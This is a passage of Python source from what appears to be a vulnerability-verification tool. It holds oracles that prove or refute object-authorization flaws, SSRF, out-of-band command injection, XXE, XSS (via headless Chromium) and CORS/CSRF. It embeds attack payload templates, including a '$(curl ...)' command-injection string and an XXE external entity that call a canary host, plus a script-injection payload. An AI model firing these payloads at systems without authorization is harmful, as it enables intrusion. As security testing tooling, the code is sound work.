                "response exceeded the inline evidence limit; nonce controls unverifiable - narrow the query",
                ev,
            )
        if body_mode and any(_ambiguous_nonce(response, field) for response in ex.values()):
            return Verdict(
                "unprovable", "C",
                "ambiguous nonce fields (aliases or batching); submit one unaliased object per request",
                ev,
            )
        if body_mode:
            if not _no_object(a_missing, field):
                return Verdict("refuted", "B", "missing-object control returned sealed data or an ambiguous response", ev)
        elif a_missing["status"] != 404:
            return Verdict(
                "refuted",
                "B",
                f"missing object returns {a_missing['status']}, not 404: existence differs for other reasons",
                ev,
            )
        if a_other["status"] != 200:
            return Verdict("refuted", "A", f"other identity's object returned {a_other['status']}", ev)
        a_own = ex.get("a_own")
        if a_own and a_own["status"] != 200:
            return Verdict("refuted", "A", "own object not readable; identity is broken, not authorization", ev)
        b_other = ex.get("b_other")
        if b_other and b_other["status"] != 200:
            return Verdict("refuted", "A", "owner cannot read own object; fixture is inconsistent", ev)
        other_nonce = _nonce_of(a_other, field)
        a_anon = ex.get("a_anon")
        if a_anon and a_anon["status"] == 200 and other_nonce and _nonce_of(a_anon, field) == other_nonce:
            return Verdict(
                "unprovable",
                "B",
                "anonymous request returns the same object: there is no authentication boundary here, "
                "so this is unauthenticated access, not broken object-level authorization",
                ev,
            )
        if body_mode and not other_nonce and _no_object(a_other, field):
            return Verdict("refuted", "A", "cross-identity request returned no object", ev)
        if not other_nonce:
            return Verdict(
                "inconclusive",
                "C",
                f"200 returned but no nonce field {field!r}: shared/empty object, not cross-tenant read",
                ev,
            )
        own_nonce = _nonce_of(a_own, field) if a_own else None
        if body_mode and not own_nonce:
            return Verdict("unprovable", "C", "own-object control returned no sealed nonce", ev)
        if own_nonce and other_nonce == own_nonce:
            return Verdict("refuted", "A", "same nonce for both identities: server ignores the identity", ev)
        if body_mode and b_other and _nonce_of(b_other, field) != other_nonce:
            return Verdict("refuted", "A", "owner control returned a different object; fixture is inconsistent", ev)
        return Verdict("proven", "A", "cross-identity object read with sealed nonce and object controls", ev)


def _body_json(res: dict):
    try:
        return json.loads(res.get("body", ""))
    except (json.JSONDecodeError, TypeError):
        return None


def _nonce_of(res: dict, field: str):
    obj = _body_json(res)
    if isinstance(obj, dict):
        if "." in field:
            value = obj
            for part in field.split("."):
                if not isinstance(value, dict) or part not in value:
                    return None
                value = value[part]
            return value if not isinstance(value, (dict, list)) else None
        value = obj.get(field)
        return value if not isinstance(value, (dict, list)) else None
    m = re.search(rf'"{re.escape(field)}"\s*:\s*"([^"]+)"', res.get("body", ""))
    return m.group(1) if m else None


def _has_nonce(res: dict, field: str) -> bool:
    return bool(_nonce_of(res, field))


def _field_values(value, field: str) -> list:
    found = []
    if isinstance(value, dict):
        for key, item in value.items():
            if key == field:
                found.append(item)
            else:
                found.extend(_field_values(item, field))
    elif isinstance(value, list):
        for item in value:
            found.extend(_field_values(item, field))
    return found


def _ambiguous_nonce(res: dict, field: str) -> bool:
    terminal = field.rsplit(".", 1)[-1]
    obj = _body_json(res)
    if isinstance(obj, (dict, list)):
        values = [value for value in _field_values(obj, terminal) if value not in (None, "")]
        return len(values) > 1
    return len(re.findall(rf'"{re.escape(terminal)}"\s*:\s*"([^"]+)"', res.get("body", ""))) > 1


def _no_object(res: dict, field: str) -> bool:
    terminal = field.rsplit(".", 1)[-1]
    if _has_nonce(res, field) or _has_nonce(res, terminal):
        return False
    obj = _body_json(res)
    if any(value not in (None, "") for value in _field_values(obj, terminal)):
        return False
    if res["status"] == 404:
        return True
    if res["status"] != 200 or not isinstance(obj, dict) or "data" not in obj:
        return False
    data = obj["data"]
    if data is None:
        return True
    return isinstance(data, dict) and any(value is None for value in data.values())


# --------------------------------------------------------------------------- SSRF


class SsrfOob(Oracle):
    name = "ssrf.oob"
    grade = "B"
    doc = "Target fetches an out-of-band canary URL carrying a fresh nonce; the same endpoint without the parameter must stay silent."
    requires = ("url_template",)
    optional = ("control_url", "method", "body", "wait", "identity_a", "headers_a")

    def collect(self, ctx: Ctx, p: dict) -> dict:
        if not ctx.canary:
            raise ValueError("ssrf.oob needs a canary listener (hx canary, or --canary)")
        if "{nonce}" not in p["url_template"]:
            raise ValueError(
                "url_template must contain {nonce} (e.g. http://target/fetch?url={canary}/{nonce}); "
                "a fixed URL cannot distinguish a real fetch from a cached or pre-existing one"
            )
        nonce = rand_hex(8)
        t0 = time.time()
        template = p["url_template"].replace("{canary}", ctx.canary.url().rstrip("/"))
        url = template.replace("{nonce}", nonce)
        method = p.get("method", "GET")
        ident = ctx.resolve_identity(p, "a")
        main = ctx.fetch(url, method, ident, p.get("body"), follow=False)
        control_url = p.get("control_url") or template.split("?")[0]
        ctrl = ctx.fetch(control_url, method, ident, follow=False) if control_url else None
        deadline = time.time() + float(p.get("wait", 3))
        while time.time() < deadline and not any(nonce in h.get("path", "") for h in ctx.canary_hits(t0)):
            time.sleep(0.1)
        time.sleep(0.2)
        hits = [h for h in ctx.canary_hits(t0) if nonce in h.get("path", "")]
        ctl_hits = [h for h in ctx.canary_hits(t0) if nonce in h.get("path", "") and "-ctl" in h.get("path", "")]
        return {"nonce": nonce, "main": main, "control": ctrl, "control_missing": ctrl is None,
                "hits": hits, "control_hits": ctl_hits, "harness_ua": ctx.UA}

    def decide(self, ev: dict) -> Verdict:
        hits = ev["hits"]
        if not hits:
            if ev["main"]["status"] == 0:
                return Verdict("unprovable", "C", "target unreachable", ev)
            return Verdict("refuted", "B", "no out-of-band interaction within the window", ev)
        if ev["control_hits"]:
            return Verdict("inconclusive", "C", "control request also fired: the hit is not attributable to the parameter", ev)
        uas = {(h.get("headers", {}).get("user-agent") or "").lower() for h in hits}
        harness_only = all(ev["harness_ua"].lower() in ua for ua in uas)
        if harness_only:
            return Verdict("inconclusive", "C", "interaction carried our own user-agent: inspect the request chain", ev)
        return Verdict(
            "proven",
            "B" if ev["control_missing"] else "A",
            "target-side fetch of an internal canary URL"
            + (" (no control request was sent)" if ev["control_missing"] else " with a silent control"),
            ev,
        )


# --------------------------------------------------------------------------- OOB injection


OOB_CMD_PAYLOAD = "$(curl -s {canary}/{nonce})"
OOB_XXE_PAYLOAD = (
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY hx SYSTEM "{canary}/{nonce}">]>'
    "<root>&hx;</root>"
)
OOB_XML_ENTITY = re.compile(
    r"<!DOCTYPE\s+([A-Za-z_][\w.:-]*)\s*\[\s*<!ENTITY\s+([A-Za-z_][\w.:-]*)\s+SYSTEM\s+"
    r"([\"'])(.*?)\3\s*>\s*\]\s*>",
    re.I | re.S,
)


def _loopback_host(host: str | None) -> bool:
    host = (host or "").lower()
    if host == "localhost":
        return True
    try:
        return ipaddress.ip_address(host).is_loopback
    except ValueError:
        return False


class OobInject(Oracle):
    name = "oob.inject"
    grade = "A"
    doc = (
        "kind=cmd or xxe; {payload} in url_template/body carries a fresh canary nonce. Grade A needs "
        "a silent bare-URL control, non-harness attribution and no reflection; HTTP canary only, not DNS."
    )
    requires = ("kind", "url_template")
    optional = ("body", "payload_template", "method", "control", "wait", "identity_a", "headers_a")

    def finding_key(self, p: dict) -> str:
        key = super().finding_key(p)
        return f"{key}#{p.get('kind', '')}" if key else ""

    @staticmethod
    def _payload(kind: str, template: str | None, canary: str, nonce: str) -> str:
        template = template or (OOB_CMD_PAYLOAD if kind == "cmd" else OOB_XXE_PAYLOAD)
        if "{canary}" not in template or "{nonce}" not in template:
            raise ValueError("payload_template must contain {canary} and {nonce}")
        if len(template) > 16384:
            raise ValueError("payload_template is too large")
        payload = template.replace("{canary}", canary).replace("{nonce}", nonce)
        url = re.escape(canary + "/" + nonce)
        if kind == "cmd":
            substitution = re.search(r"\$\([^)\r\n]*" + url + r"[^)\r\n]*\)", payload)
            backticks = re.search(r"`[^`\r\n]*" + url + r"[^`\r\n]*`", payload)
            if not (substitution or backticks):
                raise ValueError("cmd payload must embed the canary nonce inside $(...) or backticks")
            return payload
        try:
            minidom.parseString(payload)
        except Exception as e:
            raise ValueError(f"xxe payload is not well-formed XML: {e}") from e
        match = OOB_XML_ENTITY.search(payload)
        if not match or len(re.findall(r"<!ENTITY\b", payload, re.I)) != 1:
            raise ValueError("xxe payload needs one internal DOCTYPE entity declared with SYSTEM")
        entity, system = match.group(2), match.group(4)
        if not system.startswith(canary + "/") or nonce not in system:
            raise ValueError("xxe SYSTEM entity must contain the canary URL and fresh nonce")
        if not re.search(rf"&{re.escape(entity)};", payload[match.end():]):
            raise ValueError("xxe payload must reference its external entity in the document element")
        return payload

    def collect(self, ctx: Ctx, p: dict) -> dict:
        if not ctx.canary:
            raise ValueError("oob.inject needs a canary listener (hx canary, or --canary)")
        kind = p["kind"].lower()
        if kind not in ("cmd", "xxe"):
            raise ValueError("oob.inject kind must be 'cmd' or 'xxe'")
        template = p["url_template"]
        body_template = p.get("body")
        if kind == "xxe" and body_template is None:
            body_template = "{payload}"
        if body_template is not None and not isinstance(body_template, str):
            raise ValueError("oob.inject body must be a string template containing {payload}")
        if kind == "xxe" and body_template is not None and body_template.strip() != "{payload}":
            raise ValueError(
                "xxe body must be exactly '{payload}' (or omit body); payload_template already supplies "
                "the full XML document"
            )
        if "{payload}" not in template and not (body_template and "{payload}" in body_template):
            raise ValueError("url_template or body must contain {payload} so the probe reaches the target")
        nonce, control_nonce = rand_hex(8), rand_hex(8)
        canary = ctx.canary.url().rstrip("/")
        payload = self._payload(kind, p.get("payload_template"), canary, nonce)
        control_url = f"{canary}/{control_nonce}"
        control_payload = (
            control_url if kind == "cmd"
            else f'<?xml version="1.0"?><root>{control_url}</root>'
        )
        method = p.get("method", "POST" if kind == "xxe" else "GET").upper()
        headers = ctx.resolve_identity(p, "a") or {}
        if body_template is not None:
            headers = {**headers, "Content-Type": "application/xml" if kind == "xxe" else "text/plain"}

        def request(value: str) -> dict:
            url = template.replace("{payload}", urllib.parse.quote(value, safe=""))
            body = body_template.replace("{payload}", value) if body_template is not None else None
            return ctx.fetch(url, method, headers, body, follow=False)

        t0 = time.time()
        main = request(payload)
        control = request(control_payload) if p.get("control", True) else None
        deadline = time.time() + float(p.get("wait", 2))
        while time.time() < deadline:
            time.sleep(min(0.05, max(0, deadline - time.time())))
        hits = [h for h in ctx.canary_hits(t0) if nonce in h.get("path", "")]
        control_hits = [h for h in ctx.canary_hits(t0) if control_nonce in h.get("path", "")]
        return {
            "kind": kind, "nonce": nonce, "control_nonce": control_nonce, "canary": canary,
            "payload": payload, "control_payload": control_payload,
            "main": main, "control": control, "hits": hits, "control_hits": control_hits,
            "harness_ua": ctx.UA, "wait": float(p.get("wait", 2)),
        }

    def decide(self, ev: dict) -> Verdict:
        hits, control = ev["hits"], ev.get("control")
        controlled = control is not None and control.get("status", 0) != 0
        if ev["control_hits"]:
            return Verdict("inconclusive", "C", "the inert control also fired: the hit is not attributable", ev)
        if not hits:
            if ev["main"].get("status", 0) == 0:
                return Verdict("unprovable", "C", "target unreachable", ev)
            target_host = urllib.parse.urlsplit(ev["main"].get("url", "")).hostname
            canary_host = urllib.parse.urlsplit(ev.get("canary", "")).hostname
            if _loopback_host(canary_host) and target_host and not _loopback_host(target_host):
                return Verdict(
                    "unprovable", "C",
                    "no hit; a loopback canary may be unreachable from the target origin, so absence is not proven",
                    ev,
                )
            return Verdict(
                "refuted", "A" if controlled else "B",
                "no canary interaction in the wait window"
                + ("; the inert control was silent too" if controlled else "; no usable control ran"),
                ev,
            )
        if control is not None and not controlled:
            return Verdict("inconclusive", "C", "the control request failed; attribution is incomplete", ev)
        main = ev["main"]
        reflected = ev["nonce"] in main.get("body", "") or any(
            ev["nonce"] in str(value) for value in main.get("headers", {}).values()
        )
        if reflected or main.get("body_artifact"):
            return Verdict(
                "inconclusive", "C",
                "the nonce was reflected or the response was truncated; reflection cannot be excluded", ev,
            )
        if any(ev["harness_ua"].lower() in (h.get("headers", {}).get("user-agent") or "").lower() for h in hits):
            return Verdict("inconclusive", "C", "a canary hit carried our own user-agent", ev)
        return Verdict(
            "proven", "A" if controlled else "B",
            f"{ev['kind']} payload caused a fresh-nonce target-side canary fetch"
            + (" with a silent inert control" if controlled else " (no control ran; signal only)"),
            ev,
        )


# --------------------------------------------------------------------------- XSS


PAYLOAD = "<script>document.documentElement.setAttribute('data-hx','{nonce}')</script>"


class _AttributeParser(html.parser.HTMLParser):
    def __init__(self, name: str):
        super().__init__()
        self.name = name
        self.values: list[str] = []

    def handle_starttag(self, _tag: str, attrs: list[tuple[str, str | None]]):
        self.values.extend(value or "" for key, value in attrs if key.lower() == self.name)


def _attribute_values(markup: str, name: str) -> list[str]:
    parser = _AttributeParser(name.lower())
    parser.feed(markup or "")
    parser.close()
    return parser.values


def _runtime_attribute(dom: str, source: str | None, name: str, value: str) -> bool:
    if not dom or source is None:
        return False
    return value in _attribute_values(dom, name) and value not in _attribute_values(source, name)


class XssExecute(Oracle):
    name = "xss.execute"
    grade = "A"
    doc = "Prove script execution in Chromium; optional login_url + identity_marker requires an authenticated private DOM and anonymous controls."
    requires = ("base", "path")
    optional = (
        "view_path", "param", "method", "payload", "browser", "identity_a", "headers_a",
        "login_url", "identity_marker",
    )

    def collect(self, ctx: Ctx, p: dict) -> dict:
        if "{nonce}" not in p.get("payload", PAYLOAD):
            raise ValueError("payload must contain {nonce}; otherwise execution cannot be attributed")
        login_url = p.get("login_url")
        ident = ctx.resolve_identity(p, "a")
        if login_url:
            if not p.get("identity_marker") or not ident:
                raise ValueError("authenticated xss.execute requires identity_marker and identity_a or headers_a")
            if "{next}" not in login_url:
                raise ValueError("login_url must contain {next} so the browser reaches the rendered view")
        nonce = rand_hex(8)
        payload = p.get("payload", PAYLOAD).replace("{nonce}", nonce)
        base = p["base"].rstrip("/")
        action = base + p["path"]
        method = p.get("method", "POST").upper()
        field_name = p.get("param", "comment")
        if method == "POST":
            body = urllib.parse.urlencode({field_name: payload})
            hdrs = {"Content-Type": "application/x-www-form-urlencoded", **(ident or {})}
            submit = ctx.fetch(action, "POST", hdrs, body, follow=True)
        else:
            q = urllib.parse.urlencode({field_name: payload})
            submit = ctx.fetch(action + ("&" if "?" in action else "?") + q, "GET", ident, follow=True)
        view_url = base + p.get("view_path", p["path"].split("?")[0])
        view = ctx.fetch(view_url, "GET", ident, follow=True)
        if login_url:
            anonymous = ctx.fetch(view_url, "GET", follow=True)
            login = login_url.replace("{next}", urllib.parse.quote(view_url, safe=""))
            dom, browser_error, browser_decisions = ctx.browser(login)
            anonymous_dom, anonymous_error, anonymous_decisions = ctx.browser(view_url)
        else:
            anonymous = anonymous_dom = None
            anonymous_error = ""
            anonymous_decisions = []
            dom, browser_error, browser_decisions = ctx.browser(view_url)
        return {
            "nonce": nonce, "payload": payload, "submit": submit, "page": view,
            "dom": dom, "browser_error": browser_error, "login_url": login_url,
            "identity_marker": p.get("identity_marker", ""), "anonymous_page": anonymous,
            "anonymous_dom": anonymous_dom, "anonymous_error": anonymous_error,
            "browser_decisions": browser_decisions, "anonymous_decisions": anonymous_decisions,
        }

    def decide(self, ev: dict) -> Verdict:
        if ev.get("login_url"):
            return self._decide_authenticated(ev)
        nonce = ev["nonce"]
        dom = ev.get("dom") or ""
        page = ev["page"]
        if nonce in _attribute_values(dom, "data-hx"):
            if page.get("body_artifact"):
                return Verdict("inconclusive", "C", "source was truncated; a static marker cannot be excluded", ev)
            if _runtime_attribute(dom, page.get("body", ""), "data-hx", nonce):
                return Verdict("proven", "A", "script executed in a browser: nonce written to the DOM at runtime", ev)
        return self._decide_unconfirmed(ev)

    def _decide_authenticated(self, ev: dict) -> Verdict:
        nonce, marker = ev["nonce"], ev["identity_marker"]
        page, anonymous = ev["page"], ev["anonymous_page"]
        if page.get("status", 0) == 0 or anonymous.get("status", 0) == 0:
            return Verdict("unprovable", "C", "identity control transport failed", ev)
        if marker not in page.get("body", ""):
            return Verdict("unprovable", "C", "authenticated HTTP view lacks the sealed identity marker", ev)
        if anonymous.get("status") == 200 and marker in anonymous.get("body", ""):
            return Verdict("unprovable", "B", "identity marker is public; there is no authentication boundary", ev)
        dom, anonymous_dom = ev.get("dom") or "", ev.get("anonymous_dom") or ""
        if (page.get("body_artifact") or anonymous.get("body_artifact")) and (
            nonce in _attribute_values(dom, "data-hx")
            or nonce in _attribute_values(anonymous_dom, "data-hx")
        ):
            return Verdict("inconclusive", "C", "source was truncated; a static marker cannot be excluded", ev)
        executed = _runtime_attribute(dom, page.get("body", ""), "data-hx", nonce)
        anonymous_executed = _runtime_attribute(
            anonymous_dom, anonymous.get("body", ""), "data-hx", nonce
        )
        if anonymous_dom and (marker in anonymous_dom or anonymous_executed):
            return Verdict("unprovable", "B", "anonymous browser reached the protected marker or execution", ev)
        if executed:
            if marker not in dom:
                return Verdict("unprovable", "C", "script executed outside the sealed identity context", ev)
            if not anonymous_dom:
                return Verdict("inconclusive", "B", f"anonymous browser control unavailable: {ev['anonymous_error']}", ev)
            return Verdict("proven", "A", "script executed in the authenticated private DOM; anonymous controls were refused", ev)
        verdict = self._decide_unconfirmed(ev)
        if verdict.status == "refuted" and dom and anonymous_dom and marker in dom and marker not in anonymous_dom:
            return Verdict("refuted", "A", "authenticated private DOM rendered the payload inert; anonymous controls were refused", ev)
        return verdict

    def _decide_unconfirmed(self, ev: dict) -> Verdict:
        nonce = ev["nonce"]
        page = ev["page"]
        body = page.get("body", "")
        if nonce not in body:
            return Verdict("refuted", "B", "payload not reflected in the rendered page", ev)
        if not _executable_context(body, nonce):
            return Verdict("refuted", "B", "nonce present but escaped or inert (no executable context)", ev)
        csp = page.get("headers", {}).get("content-security-policy", "")
        if "script-src" in csp and "unsafe-inline" not in csp and "nonce-" not in csp:
            return Verdict("unprovable", "C", f"injectable but CSP blocks inline execution: {csp[:120]}", ev)
        why = ev.get("browser_error") or "no browser confirmed execution"
        if ev.get("login_url") and not ev.get("anonymous_dom"):
            why = f"{why}; anonymous control: {ev.get('anonymous_error') or 'unavailable'}"
        return Verdict("inconclusive", "B", f"payload sits in an executable context but execution is unconfirmed ({why})", ev)


def _executable_context(body: str, nonce: str) -> bool:
    """True when the nonce appears inside a <script> block or an on*= handler, unescaped."""
    for m in re.finditer(r"<script\b[^>]*>(.*?)</script>", body, re.I | re.S):
        if nonce in m.group(1):
            return True
    for m in re.finditer(r"<[^>]+\son\w+\s*=\s*(\"[^\"]*\"|'[^']*'|[^\s>]+)", body, re.I):
        if nonce in m.group(1):
            return True
    if re.search(rf"<script\b[^>]*\bsrc\s*=\s*[\"'][^\"']*{re.escape(nonce)}", body, re.I):
        return True
    return False


def browser_executable() -> str | None:
    exe = next(
        (path for name in ("chromium", "chromium-browser", "google-chrome", "chrome", "msedge")
         if (path := shutil.which(name))),
        None,
    )
    if exe:
        return exe
    candidates = []
    for root in (os.environ.get("PROGRAMFILES"), os.environ.get("PROGRAMFILES(X86)"), os.environ.get("LOCALAPPDATA")):
        if not root:
            continue
        candidates.extend((
            os.path.join(root, "Google", "Chrome", "Application", "chrome.exe"),
            os.path.join(root, "Microsoft", "Edge", "Application", "msedge.exe"),
        ))
    return next((path for path in candidates if os.path.isfile(path)), None)


def _ws_send_frame(sock: socket.socket, opcode: int, payload: bytes) -> None:
    head = bytearray([0x80 | opcode])
    n = len(payload)
    if n < 126:
        head.append(0x80 | n)
    elif n < 65536:
        head.append(0x80 | 126)
        head.extend(struct.pack(">H", n))
    else:
        head.append(0x80 | 127)
        head.extend(struct.pack(">Q", n))
    mask = os.urandom(4)
    head.extend(mask)
    masked = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
    sock.sendall(bytes(head) + masked)


def _ws_recv_message(sock: socket.socket) -> str | None:
    chunks: list[bytes] = []
    while True:
        def read_exact(count: int) -> bytes:
            buf = b""
            while len(buf) < count:
                part = sock.recv(count - len(buf))
                if not part:
                    raise ConnectionError("DevTools socket closed")
                buf += part
            return buf

        first, second = read_exact(2)
        fin, opcode = bool(first & 0x80), first & 0x0F
        masked, length = bool(second & 0x80), second & 0x7F
        if length == 126:
            length = struct.unpack(">H", read_exact(2))[0]
        elif length == 127:
            length = struct.unpack(">Q", read_exact(8))[0]
        mask = read_exact(4) if masked else None
        payload = read_exact(length)
        if mask:
            payload = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
        if opcode == 9:  # ping
            _ws_send_frame(sock, 10, payload)
            continue
        if opcode == 8:  # close
            return None
        if opcode in (0, 1, 2):
            chunks.append(payload)
            if fin:
                return b"".join(chunks).decode("utf-8", "replace")


def _ws_connect(url: str, timeout: float = 5.0) -> socket.socket:
    parts = urllib.parse.urlsplit(url)
    sock = socket.create_connection((parts.hostname, parts.port or 80), timeout=timeout)
    key = base64.b64encode(os.urandom(16)).decode()
    path = parts.path + (("?" + parts.query) if parts.query else "")
    request = (
        f"GET {path} HTTP/1.1\r\nHost: {parts.hostname}:{parts.port or 80}\r\n"
        f"Upgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    )
    sock.sendall(request.encode())
    response = b""
    while b"\r\n\r\n" not in response:
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("DevTools websocket handshake failed")
        response += chunk
    if b" 101 " not in response.split(b"\r\n", 1)[0]:
        raise ConnectionError("DevTools websocket rejected")
    return sock


def _stop_browser(proc: subprocess.Popen) -> None:
    if os.name == "nt":
        try:
            subprocess.run(["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                           capture_output=True, timeout=10)
        except Exception:  # noqa: BLE001
            pass
    else:
        try:
            os.killpg(proc.pid, signal.SIGKILL)
        except Exception:  # noqa: BLE001
            pass
    try:
        proc.kill()
    except Exception:  # noqa: BLE001
        pass


def _browser_dom_cdp(exe: str, url: str, timeout: float, profile: str, proxy) -> tuple[str | None, str]:
    """Dump the post-script DOM over DevTools, auto-dismissing alert/confirm dialogs."""
    command = [
        exe, "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage",
        "--disable-background-networking", "--disable-extensions", "--disable-sync",
        "--no-first-run", "--no-default-browser-check", f"--user-data-dir={profile}",
        "--remote-debugging-port=0",
    ]
    if proxy:
        command.extend((f"--proxy-server={proxy.env()['HTTP_PROXY']}", "--proxy-bypass-list=<-loopback>"))
    command.append("about:blank")
    proc = subprocess.Popen(
        command, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True,
        encoding="utf-8", errors="replace", start_new_session=True,
    )
    lines: list[str] = []
    lock = threading.Lock()

    def reader() -> None:
        try:
            for line in proc.stderr or []:
                with lock:
                    lines.append(line)
        except Exception:  # noqa: BLE001
            pass

    reader_thread = threading.Thread(target=reader, daemon=True)
    reader_thread.start()
    sock = None
    try:
        deadline = time.time() + min(10.0, max(3.0, timeout / 3))
        ws_url = None
        while time.time() < deadline:
            with lock:
                snapshot = list(lines)
            for line in snapshot:
                match = re.search(r"DevTools listening on (ws://\S+)", line)
                if match:
                    ws_url = match.group(1)
                    break
            if ws_url:
                break
            if proc.poll() is not None:
                break
            time.sleep(0.05)
        if not ws_url:
            raise RuntimeError("Chrome DevTools endpoint did not start")
        parts = urllib.parse.urlsplit(ws_url)
        devtools = f"http://{parts.hostname}:{parts.port}"
        page_ws = None
        for _ in range(20):
            try:
                with urllib.request.urlopen(devtools + "/json/list", timeout=2) as resp:
                    targets = json.loads(resp.read().decode())
                page = next((t for t in targets if t.get("type") == "page" and t.get("webSocketDebuggerUrl")), None)
                if page:
                    page_ws = page["webSocketDebuggerUrl"]
                    break
            except Exception:  # noqa: BLE001
                pass
            time.sleep(0.05)
        if not page_ws:
            raise RuntimeError("Chrome DevTools page target missing")
        sock = _ws_connect(page_ws, timeout=5)
        counter = [0]

        def send(method: str, params: dict | None = None) -> int:
            counter[0] += 1
            _ws_send_frame(sock, 1, json.dumps({"id": counter[0], "method": method, "params": params or {}}).encode())
            return counter[0]

        def pump_until(predicate, until: float) -> dict:
            while time.time() < until:
                sock.settimeout(max(0.05, until - time.time()))
                message = _ws_recv_message(sock)
                if message is None:
                    raise RuntimeError("Chrome DevTools socket closed")
                data = json.loads(message)
                if data.get("method") == "Page.javascriptDialogOpening":
                    send("Page.handleJavaScriptDialog", {"accept": True})
                if predicate(data):
                    return data
            raise TimeoutError("browser timed out")

        page_id = send("Page.enable")
        pump_until(lambda d: d.get("id") == page_id, time.time() + 5)
        runtime_id = send("Runtime.enable")
        pump_until(lambda d: d.get("id") == runtime_id, time.time() + 5)
        nav_id = send("Page.navigate", {"url": url})
        nav_deadline = time.time() + max(1.0, timeout - 1.0)
        loaded = False
        while time.time() < nav_deadline and not loaded:
            sock.settimeout(max(0.05, nav_deadline - time.time()))
            message = _ws_recv_message(sock)
            if message is None:
                raise RuntimeError("Chrome DevTools socket closed during navigation")
            data = json.loads(message)
            if data.get("method") == "Page.javascriptDialogOpening":
                send("Page.handleJavaScriptDialog", {"accept": True})
            if data.get("method") == "Page.loadEventFired":
                loaded = True
            elif data.get("id") == nav_id and data.get("error"):
                raise RuntimeError(f"navigation failed: {data['error']}")
        if not loaded:
            raise TimeoutError("browser timed out")
        end = time.time() + 0.25
        while time.time() < end:
            try:
                sock.settimeout(max(0.01, end - time.time()))
                message = _ws_recv_message(sock)
            except (socket.timeout, TimeoutError):
                break
            if message is None:
                break
            data = json.loads(message)
            if data.get("method") == "Page.javascriptDialogOpening":
                send("Page.handleJavaScriptDialog", {"accept": True})
        eval_id = send("Runtime.evaluate", {"expression": "document.documentElement.outerHTML", "returnByValue": True})
        result = pump_until(lambda d: d.get("id") == eval_id, time.time() + 5)
        dom = ((result.get("result") or {}).get("result") or {}).get("value")
        if not dom or not str(dom).strip():
            raise RuntimeError("empty dom")
        return str(dom), ""
    finally:
        if sock:
            try:
                sock.close()
            except Exception:  # noqa: BLE001
                pass
        _stop_browser(proc)
        try:
            if proc.stderr:
                proc.stderr.close()
        except Exception:  # noqa: BLE001
            pass
        try:
            proc.wait(timeout=5)
        except Exception:  # noqa: BLE001
            pass
        reader_thread.join(timeout=2)


def _browser_dom_dump(exe: str, url: str, timeout: float, profile: str, proxy) -> tuple[str | None, str]:
    command = [
        exe, "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage",
        "--disable-background-networking", "--disable-extensions", "--disable-sync",
        "--no-first-run", "--no-default-browser-check", f"--user-data-dir={profile}",
    ]
    if proxy:
        command.extend((f"--proxy-server={proxy.env()['HTTP_PROXY']}", "--proxy-bypass-list=<-loopback>"))
    command.extend(("--virtual-time-budget=4000", "--dump-dom", url))
    try:
        out = subprocess.run(
            command, capture_output=True, timeout=timeout, text=True, encoding="utf-8", errors="replace"
        )
        dom = out.stdout or ""
        if dom.strip():
            return dom, ""
        error = (out.stderr or "empty dom").strip().splitlines()[-1][:300] if out.stderr else "empty dom"
        return None, error
    except subprocess.TimeoutExpired:
        return None, f"chromium timed out after {timeout}s"
    except OSError as e:
        return None, f"chromium failed to start: {e}"


def _browser_dom(url: str, timeout: float = 30.0, scope=None, evidence=None) -> tuple[str | None, str, list[dict]]:
    """Dump the post-script DOM in a fresh profile, with every request behind the scope proxy."""
    exe = browser_executable()
    if not exe:
        return None, "no Chromium/Chrome/Edge binary found", []
    profile = tempfile.mkdtemp(prefix="hx-chrome-")
    proxy = None
    dom, error, decisions = None, "", []
    try:
        if scope is not None:
            from .egress import EgressProxy

            proxy = EgressProxy(scope).start()
        try:
            dom, error = _browser_dom_cdp(exe, url, timeout, profile, proxy)
        except Exception as e:  # noqa: BLE001
            text = str(e)
            if isinstance(e, OSError) or "did not start" in text or "target missing" in text:
                fallback_profile = tempfile.mkdtemp(prefix="hx-chrome-")
                try:
                    dom, error = _browser_dom_dump(exe, url, timeout, fallback_profile, proxy)
                finally:
                    shutil.rmtree(fallback_profile, ignore_errors=True)
            elif isinstance(e, TimeoutError) or "timed out" in text:
                dom, error = None, f"chromium timed out after {timeout}s"
            else:
                dom, error = None, text[:300]
    finally:
        if proxy:
            decisions = list(proxy.decisions)
            if evidence:
                evidence.emit("browser.network", url=url, decisions=decisions)
            proxy.stop()
        shutil.rmtree(profile, ignore_errors=True)
    return dom, error, decisions


# --------------------------------------------------------------------------- authenticated browser CORS/CSRF


def _origin(url: str) -> tuple[str, str, int] | None:
    try:
        parts = urllib.parse.urlsplit(url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            return None
        return parts.scheme.lower(), parts.hostname.lower(), parts.port or (443 if parts.scheme == "https" else 80)
    except ValueError:
        return None


def _decision_target(url: str) -> str:
    parts = urllib.parse.urlsplit(url)
    origin = _origin(url)
    return f"{parts.hostname}:{origin[2]}{parts.path or '/'}" if origin else ""


def _cross_origin_decision(decisions: list[dict], target_url: str, attack_url: str, method: str) -> bool:
    origin, target = _origin(attack_url), _decision_target(target_url)
    if origin is None or not target:
        return False
    return any(
        decision.get("allow")
        and decision.get("method") == method
        and decision.get("target") == target
        and _origin(decision.get("origin", "")) == origin
        for decision in decisions
    )


class BrowserIdentity(Oracle):
    name = "browser.identity"
    grade = "A"
    doc = "kind=cors|csrf; login_url redirects to a second-origin attack_url. CORS proves a private credentialed DOM read; CSRF proves fresh authenticated state change with anonymous controls."
    requires = ("kind", "base", "path", "login_url", "attack_url", "identity_marker")
    optional = (
        "read_path", "identity_path", "value_template", "value_path", "field", "identity_a", "headers_a", "browser_timeout",
    )

    def finding_key(self, p: dict) -> str:
        key = super().finding_key(p)
        return f"{key}#{p.get('kind', '')}" if key else ""

    def collect(self, ctx: Ctx, p: dict) -> dict:
        kind = p["kind"].lower()
        if kind not in ("cors", "csrf"):
            raise ValueError("browser.identity kind must be 'cors' or 'csrf'")
        ident = ctx.resolve_identity(p, "a")
        marker = p["identity_marker"]
        if not ident or not isinstance(marker, str) or not marker:
            raise ValueError("browser.identity requires identity_marker and identity_a or headers_a")
